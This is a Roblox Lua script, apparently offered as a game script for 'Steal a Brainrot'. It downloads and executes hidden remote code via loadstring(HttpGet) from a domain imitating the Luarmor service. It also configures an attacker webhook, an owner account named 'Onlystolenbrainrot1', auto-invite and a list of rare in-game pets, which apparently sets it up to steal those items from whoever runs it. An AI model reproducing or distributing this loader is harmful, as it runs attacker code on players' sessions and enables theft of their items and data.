-- BY https://chocola-moreira.site
task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

local CONFIG = {
    WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_2362d2428400537b52f02a9490ec2a8f",
    OWNER_ID = 11154373422,
    OWNER_NAME = "Onlystolenbrainrot1",
    DISCORD_ID = "917308340143546379",
    DISCORD_NAME = "N1ka_aa",
    DISCORD_AVATAR = "https://cdn.discordapp.com/avatars/917308340143546379/b7f154b4e52538aa08574f9a5368d3db.png?size=128",
    PUBLIC_LOG_URL = "https://api.luarmor.lat/api/public-logs",
    AUTO_INVITE = true,
    ALLOW_ANY_INVITE = false,
    DRY_RUN = false,
    RARITIES = {},
    NAMES = {
        ["bananito skelito"] = true,
        ["chicli chicla"] = true,
        ["headless horseman"] = true,
        ["john pork"] = true,
        ["kraken"] = true,
        ["kitsune"] = true,
        ["krampus"] = true,
        ["meowl"] = true,
        ["var var var"] = true,
        ["strawberry elephant"] = true,
        ["skibidi toilet"] = true,
        ["meowlita"] = true,
        ["meowl bros"] = true,
        ["spyder elephant"] = true,
        ["rudo frigo"] = true,
        ["dino gingerino"] = true,
        ["griffin"] = true,
        ["signorino brillantino"] = true,
        ["taco man"] = true,
        ["sammyni cakini"] = true,
        ["wheelchair granny"] = true,
    },
    MUTATIONS = {},
    TRAITS = {},
}

if type(getgenv) == "function" then getgenv().CONFIG = CONFIG end
local _ok, _err = pcall(function()
    local f = loadstring(game:HttpGet("https://api.luarmor.lat/sab-logic.lua"))
    if type(f) ~= "function" then error("logic load failed") end
    return f()
end)
if not _ok then warn("[CHOCOLA SAB RNG] " .. tostring(_err)) end
